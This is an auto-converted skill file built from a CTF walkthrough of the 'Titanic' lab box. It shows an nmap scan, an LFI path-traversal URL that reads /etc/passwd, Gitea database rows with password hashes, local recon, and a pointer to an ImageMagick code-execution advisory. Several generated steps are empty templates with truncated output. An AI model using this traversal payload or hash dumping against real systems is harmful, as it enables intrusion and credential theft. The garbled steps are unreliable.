---
id: challenge-walkthrough-86e8af
name: Walkthrough (31eb20)
description: 1,Recon Page check By using the ffuf to enumerate the web-contents, I can only find the /book, and nothing here. But we can also find another sub-domain here dev.titanic.htb And I can find the version of Gitea Version: 1.22.1 From Exploit label, we can find a public repository Then we can find the source code of the main-domain service, and we can find the LFI for /download We can try to prove it http://titanic.htb/download?ticket=../../../../etc/passwd In this place, developer would be our target here, we can try to get its id_rsa, but there is no id_rsa to get So, let's try to get the gitea.
category: misc
triggers: [walkthrough, networking, ctf 11]
tools: [nmap, ffuf, curl, python, file, tcpdump, docker]
artifacts: [.db, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-811bf0a55c80
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-811bf0a55c80.json` (`TECH-698094661CC76A79`)
**Source validation:** `imported`

## When to use

- Walkthrough
- networking
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-16 11:19 AEDT
Nmap scan report for {target_ip}
Host is up (0.012s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 73:03:9c:76:eb:04:f1:fe:c9:e9:80:44:9c:7f:13:46 (ECDSA)
|_  256 d5:bd:1d:5e:9a:86:1c:eb:88:63:4d:5f:88:4b:7e:04 (ED25519)
80/tcp open  http    Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://titanic.htb/
|_http-server-header: Apache/2.4.52 (Ubuntu)
Service Info: Host: titanic.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.74 seconds
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin proxy:x:13:13:proxy:/bin

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: sqlite> select * from user; 1|administrator|administrator||root@titanic.htb|0|enabled|cba20ccf927d3ad0567b68161732d3fbca098ce886bbc923b4062a3960d459c08d2dfc063b2406ac9207c980c47c5d017136|pbkdf2$50000$50|0|0|0||0|||70a5bd0c1a5d23caa49030172cdcabdc|2d149e5fbd1b20cf31db3e3c6a28fc9b|en-US||1722595379|1722597477|1722597477|0|-1|1|1|0|0|0|1|0|2e1e70639ac6b0eecbdab4a3d19e0f44|root@titanic.htb|0|0|0|0|0|0|0|0|0||gitea-auto|0 2|developer|developer||developer@titanic.htb|0|enabled|e531d398946137baea70ed6a680a54385ecff131309c0bd8f225f284406b7cbc8efc5dbef30bf1682619263444ea594cfb56|pbkdf2$50000$50|0|0|0||0|||0ce6f07fc9b557bc070fa7bef76a0d15|8bf3e3452b78544f8bee9400d6936d34|en-US||1722595646|1739647463|1739647463|0|-1|1|0|0|0|0|1|0|e2d95b7e207e432f62f3508be406c11b|developer@titanic.htb|0|0|0|0|2|0|0|0|0||gitea-auto|0 3|test|test||test@test.com|0|enabled|9dc4f953ea5319eaeb3ac3e50d253993198634870708bd794bd1efa6fd43de0ba112781df

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** developer@titanic:~$ sudo -l [sudo] password for developer: Sorry, user developer may not run sudo on titanic. developer@titanic:~$ netstat -ntlp Active Internet connections (only servers) Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN - tcp 0 0 127.0.0.1:45201 0.0.0.0:* LISTEN - tcp 0 0 127.0.0.1:2222 0.0.0.0:* LISTEN - tcp 0 0 {target_ip}:53 0.0.0.0:* LISTEN - tcp 0 0 127.0.0.1:5000 0.0.0.0:* LISTEN 1167/python3 tcp 0 0 127.0.0.1:30

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: developer@titanic:/opt/app/static/assets/images$ magick --version Version: ImageMagick 7.1.1-35 Q16-HDRI x86_64 1bfce2a62:20240713 https://imagemagick.org Copyright: (C) 1999 ImageMagick Studio LLC License: https://imagemagick.org/script/license.php Features: Cipher DPC HDRI OpenMP(4.5) Delegates (built-in): bzlib djvu fontconfig freetype heic jbig jng jp2 jpeg lcms lqr lzma openexr png raqm tiff webp x xml zlib Compiler: gcc (9.4)

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** https://github.com/ImageMagick/ImageMagick/security/advisories/GHSA-8rxc-922v-phg8 Arbitrary Code Execution in `AppImage` version `ImageMagick`

## Placeholders to review

`AEDT`, `PORT`, `STATE`, `SERVICE`, `VERSION`, `ED25519`, `CPE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
